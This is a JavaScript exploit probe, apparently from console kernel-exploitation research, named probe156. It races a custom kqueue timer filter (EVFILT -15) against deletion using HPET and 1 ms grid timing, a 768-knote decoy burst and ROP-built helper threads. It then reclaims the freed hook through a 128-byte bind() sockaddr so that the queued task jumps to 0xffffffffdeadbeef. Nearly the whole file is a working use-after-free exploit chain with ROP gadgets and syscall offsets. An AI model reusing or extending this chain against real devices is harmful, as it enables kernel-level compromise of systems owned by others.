// probe156 — phase-aligned EVFILT -15 windows.
//
// What the 14.00 decompile established (gh_wheel_speed.txt):
//
//   * EVFILT -15 attach (0x8051f790) does NOT go through the callout wheel:
//     it calls sony_timer_schedule(hook, &bintime_delta), which inserts the
//     hook into the hrtimer list and arms **HPET1** through
//     sony_timer_schedule -> 0x80e674b0 -> et_start (0x80e710a0).
//     The ET callback (0x80ced150) runs the expiry function in the HPET
//     interrupt, and the callback (0x8051f960) does
//         taskqueue_enqueue(system_tq, &hook->task)
//     So the -15 enqueue time is HPET-precise (sub-us), not tick-quantised.
//
//   * nanosleep / kevent-timeout / EVFILT_TIMER are rounded up to the next
//     1 ms of sbinuptime unless proc->0xc81 == 1 (native ELF exec):
//         deadline = ((deadline + 0x418936) / 0x418937) * 0x418937
//     0x418937 sbt == exactly 1 ms.  So a sleep wake is always on an absolute
//     1 ms grid, and the grid is the same clock the -15 deadline uses.
//
// This probe turns that into a deterministic race:
//
//   main:     create fds, spawn 6 blocking-GET ticklers on Kd
//             nanosleep(1 us)          -> wakes exactly on a grid point Bm
//             spawn helper
//             arm 768 -15 decoys with the probe143/148 compressed schedule
//                 ts_i = 4.8 ms - 3.5 us*i
//             sleep 20 ms, oracle GET on K
//
//   helper:   (spawned just after Bm, so its own 1 us sleep wakes at
//             Bh = Bm + 1 ms)
//             nanosleep(1 us)          -> Bh
//             arm 5 victims with delta 5.0 ms  ->  all Dj = Bh+5ms
//             (0x3004 is a no-bind control; 0x3000..0x3003 get deadbeef)
//             nanosleep(4.5 ms)        -> wakes at grid(Bh+4.5ms) = Bh+5ms
//             sled 150 us, then 5 deletes 150 us apart:
//                 group 0: delete 0x3004, no bind (benign oracle control)
//                 groups 1..4: delete 0x3000..0x3003; bind deadbeef payload
//
//   Because Bh is the next 1 ms grid after the helper spawn, Dj is 5 ms
//   after Bh while the decoy burst ends at most 4.8 ms after the arm start
//   (which is itself just after the spawn).  The victim therefore always
//   fires after the whole burst, so its HPET callback is not stuck behind
//   the burst, and its task is queued behind several hundred decoy tasks.
//   6 ticklers keep the drain slower than the compressed enqueue burst.
//   The five deletes land 150..750 us after Dj.
//
// The bind payload reclaims the freed 0x68 hook (getsockaddr does
// malloc(128)+copyin before in_bind rejects the length).  It sets
//     hook+0x58 = ta_func    = 0xffffffffdeadbeef
//     hook+0x60 = ta_context = 0
// so the queued task calls 0xffffffffdeadbeef(0, pending) -> panic at that RIP.
//
// probe148/149 confirmed the defect and the worker's advisory CFI call;
// probe156 is the first attempt whose delete time is anchored to the timer's
// own grid instead of to the (bimodal) arm duration.
const P156_NDEC = 768;
const P156_NVIC = 5; // 0x3000..0x3004; 0x3004 is the benign control
const P156_NBIND = 4;
const P156_NTICK = 6;
const P156_SLOPE_NS = 3500;      // > max attach rate: forced head inserts
const P156_C_NS = 4800000;       // last decoy deadline after the arm start
const P156_VIC_NS = 5000000;     // victim delta from Bh (after the 4.8 ms burst)
const P156_VIC_STEP_NS = 0; // same deadline: deletes sweep after it
const P156_GRID_NS = 1000;       // main phase / helper first sleep
const P156_HELP_NS = 4500000;    // helper body sleep -> grid wake Bh+5 ms
const P156_ORACLE_NS = 20000000;
const P156_PARK_NS = 100000000000;// 100 s park, longer than the run
const P156_SLED_US = 150;
const P156_STEP_US = 150;
const P156_SA_LEN = 128;
const P156_DEC_ID0 = 0x1000;
const P156_VIC_ID0 = 0x3000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi, dword [rdi]; ret

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const SOCKET = S(0x1bb10);
  const BIND = S(0x1d210);
  const GETPID = S(0x1ba50);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;
  const ts_ns = (ns) => {
    const p = m(16);
    write64(p + 0, BigInt(Math.floor(ns / 1000000000)));
    write64(p + 8, BigInt(ns % 1000000000));
    return p;
  };
  const bt_ns = (ns) => {
    const p = m(16);
    write64(p + 0, 0n);
    write64(p + 8, frac_ns(ns));
    return p;
  };
  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };
  const slot = (off) => backing + RESULT_OFF + off;
  const kSlot = slot(0x500);
  const kdSlot = slot(0x508);
  const fdSlots = [];
  for (let j = 0; j < P156_NBIND; j++) fdSlots.push(slot(0x510 + j * 8));

  const tsPhase = ts_ns(P156_GRID_NS);
  const tsHelp = ts_ns(P156_HELP_NS);
  const tsOracle = ts_ns(P156_ORACLE_NS);
  const tsPark = ts_ns(P156_PARK_NS);
  const tsZero = ts_ns(0);

  // ---- decoy burst: 768 -15 knotes, head-insert schedule -----------------
  const decTs = m(P156_NDEC * 16);
  const decCh = m(P156_NDEC * 0x20);
  for (let i = 0; i < P156_NDEC; i++) {
    const ns = P156_C_NS - P156_SLOPE_NS * i;
    write64(decTs + i * 16 + 0, 0n);
    write64(decTs + i * 16 + 8, frac_ns(ns));
    chAt(decCh, i, P156_DEC_ID0 + i, -15, 0x1 | 0x10, 0, decTs + i * 16, 0);
  }

  // ---- victims: armed by the helper, all at deadline Bh + 5 ms ----------
  const vicTs = m(P156_NVIC * 16);
  const vicCh = m(P156_NVIC * 0x20);
  for (let j = 0; j < P156_NVIC; j++) {
    const ns = P156_VIC_NS + P156_VIC_STEP_NS * j;
    write64(vicTs + j * 16 + 0, 0n);
    write64(vicTs + j * 16 + 8, frac_ns(ns));
    chAt(vicCh, j, P156_VIC_ID0 + j, -15, 0x1 | 0x10, 0, vicTs + j * 16, 0);
  }
  const delCh = m(P156_NVIC * 0x20);
  for (let j = 0; j < P156_NVIC; j++)
    chAt(delCh, j, P156_VIC_ID0 + j, -15, 0x2, 0, 0, 0);

  // 128-byte AF_INET sockaddr reclaim payload (getsockaddr mallocs before
  // in_bind rejects sa_len != 16).  Only the four deadbeef victims bind;
  // victim 0x3004 is deleted without a reclaim so its task (if the window
  // was hit) re-activates the stale knote and the oracle reports it.
  const saBuf = m(P156_NBIND * P156_SA_LEN);
  for (let j = 0; j < P156_NBIND; j++) {
    const sa = saBuf + j * P156_SA_LEN;
    write8(sa + 0, P156_SA_LEN);
    write8(sa + 1, 2); // AF_INET
    write64(sa + 0x58, 0xffffffffdeadbeefn); // ta_func
    write64(sa + 0x60, 0n);                  // ta_context
  }

  const evbuf = m(8 * 0x20);
  const stamps = {};
  for (const name of ['m0', 'm1', 'm2', 'm3', 'h0', 'h1', 'h2', 'hd0', 'hb0'])
    stamps[name] = m(16);
  const stampCall = (buf) => [
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, buf, t.syscall_wrapper,
  ];

  // ---- helper thread: grid sleep, arm, grid sleep, delete+bind -----------
  const hst = m(0x2400);
  const hparam = m(0x68);
  const htl = m(0x40);
  const hct = m(8);
  const hpt = m(8);
  const hH = hst + 0x400;
  const hb = [];
  const B = (x) => hb.push(x);

  B(t.pop_rax);
  B(t.ret);
  // nanosleep(1 us): establish Bh on the absolute 1 ms grid
  B(t.pop_rax); B(240);
  B(t.pop_rdi); B(tsPhase);
  B(t.pop_rsi); B(0);
  B(t.syscall_wrapper);
  for (const w of stampCall(stamps.h0)) B(w);
  // arm the victims: kevent(K, vicCh, NVIC, 0, 0, 0)
  B(t.pop_rdi); B(kSlot); B(MOV_EDI);
  B(t.pop_rsi); B(vicCh);
  B(t.pop_rdx); B(P156_NVIC);
  B(t.pop_rcx); B(0);
  B(t.pop_r8); B(0);
  B(t.pop_r9); B(0);
  B(KEVENT);
  for (const w of stampCall(stamps.h1)) B(w);
  // nanosleep(4.5 ms): wakes on grid(Bh + 4.5 ms) == Bh + 5 ms
  B(t.pop_rax); B(240);
  B(t.pop_rdi); B(tsHelp);
  B(t.pop_rsi); B(0);
  B(t.syscall_wrapper);
  for (const w of stampCall(stamps.h2)) B(w);

  for (let i = 0; i < P156_SLED_US; i++) B(GETPID);

  // group 0 deletes the benign 0x3004 and does not reclaim; groups 1..4
  // delete 0x3000..0x3003 and bind the deadbeef payload.
  const groups = [
    { vic: 4, bind: -1 },
    { vic: 0, bind: 0 },
    { vic: 1, bind: 1 },
    { vic: 2, bind: 2 },
    { vic: 3, bind: 3 },
  ];
  for (let g = 0; g < groups.length; g++) {
    const grp = groups[g];
    B(t.pop_rdi); B(kSlot); B(MOV_EDI);
    B(t.pop_rsi); B(delCh + grp.vic * 0x20);
    B(t.pop_rdx); B(1);
    B(t.pop_rcx); B(0);
    B(t.pop_r8); B(0);
    B(t.pop_r9); B(0);
    B(KEVENT);
    if (g === 0) for (const w of stampCall(stamps.hd0)) B(w);
    if (grp.bind >= 0) {
      B(t.pop_rdi); B(fdSlots[grp.bind]); B(MOV_EDI);
      B(t.pop_rsi); B(saBuf + grp.bind * P156_SA_LEN);
      B(t.pop_rdx); B(P156_SA_LEN);
      B(BIND);
      if (g === 1) for (const w of stampCall(stamps.hb0)) B(w);
    }
    if (g < groups.length - 1)
      for (let i = 0; i < P156_STEP_US; i++) B(GETPID);
  }
  // park: 100 s sleep, then sleep again, forever
  const park = hb.length;
  const parkSeq = park + 2; // the pop_rax after the pop_rsp pair
  B(t.pop_rsp); B(hH + parkSeq * 8);
  B(t.pop_rax); B(240);
  B(t.pop_rdi); B(tsPark);
  B(t.pop_rsi); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rsp); B(hH + parkSeq * 8);

  globalThis.P156_HB_LEN = hb.length;
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(hparam + 0x00, t.pop_rax);
  write64(hparam + 0x10, hst);
  write64(hparam + 0x18, 0x400);
  write64(hparam + 0x20, htl);
  write64(hparam + 0x30, hct);
  write64(hparam + 0x38, hpt);

  // ---- 6 ticklers: blocking GET on Kd, loop ------------------------------
  const tickers = [];
  for (let k = 0; k < P156_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0); // patched to kdSlot below
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    tickers.push({ st, H, param });
  }
  for (const th of tickers) write64(th.H + 16 + 8, kdSlot);

  // ---- main chain -------------------------------------------------------
  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  for (let j = 0; j < P156_NBIND; j++) {
    calls.push({
      raw: [
        t.pop_rdi, 2, t.pop_rsi, 2, t.pop_rdx, 0,
        SOCKET,
        t.pop_rdi, fdSlots[j], t.store_rax,
      ],
      tag: 'sock' + j,
    });
  }
  calls.push({ raw: [KQUEUE, t.pop_rdi, kdSlot, t.store_rax], tag: 'kqd' });
  calls.push({ raw: [KQUEUE, t.pop_rdi, kSlot, t.store_rax], tag: 'kq' });

  // Ticklers first: they block on the (empty) decoy queue before Bm.
  for (let k = 0; k < P156_NTICK; k++)
    calls.push({ address: THR_NEW, args: [tickers[k].param, 0x68], tag: 'thr' + k });

  // Phase-1 grid sleep -> Bm.
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsPhase, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'phase',
  });
  calls.push({ raw: stampCall(stamps.m0), tag: 'tm0' });

  // Helper first after Bm (so its own 1 us sleep lands at Bm + 1 ms).
  calls.push({ address: THR_NEW, args: [hparam, 0x68], tag: 'helper' });
  calls.push({ raw: stampCall(stamps.m1), tag: 'tm1' });

  // Decoy burst.
  const decSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kdSlot, MOV_EDI,
      t.pop_rsi, decCh,
      t.pop_rdx, P156_NDEC,
      t.pop_rcx, 0,
      t.pop_r8, 0,
      t.pop_r9, 0,
      KEVENT,
      t.pop_rdi, decSlot, t.store_rax,
    ],
    tag: 'dec',
  });
  calls.push({ raw: stampCall(stamps.m2), tag: 'tm2' });

  // Wait past the helper's delete window, then oracle GET on K.
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsOracle, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'oraclewait',
  });

  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, getSlot, t.store_rax,
    ],
    tag: 'get',
  });

  const outputs = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'fd0', addr: fdSlots[0], length: 8 },
    { tag: 'kq', addr: kSlot, length: 8 },
    { tag: 'kqd', addr: kdSlot, length: 8 },
  ];
  for (const [tag, addr] of [
    ['tm0', stamps.m0], ['tm1', stamps.m1], ['tm2', stamps.m2],
    ['th0', stamps.h0], ['th1', stamps.h1], ['th2', stamps.h2],
    ['thd0', stamps.hd0], ['thb0', stamps.hb0],
  ])
    outputs.push({ tag, addr, length: 16 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
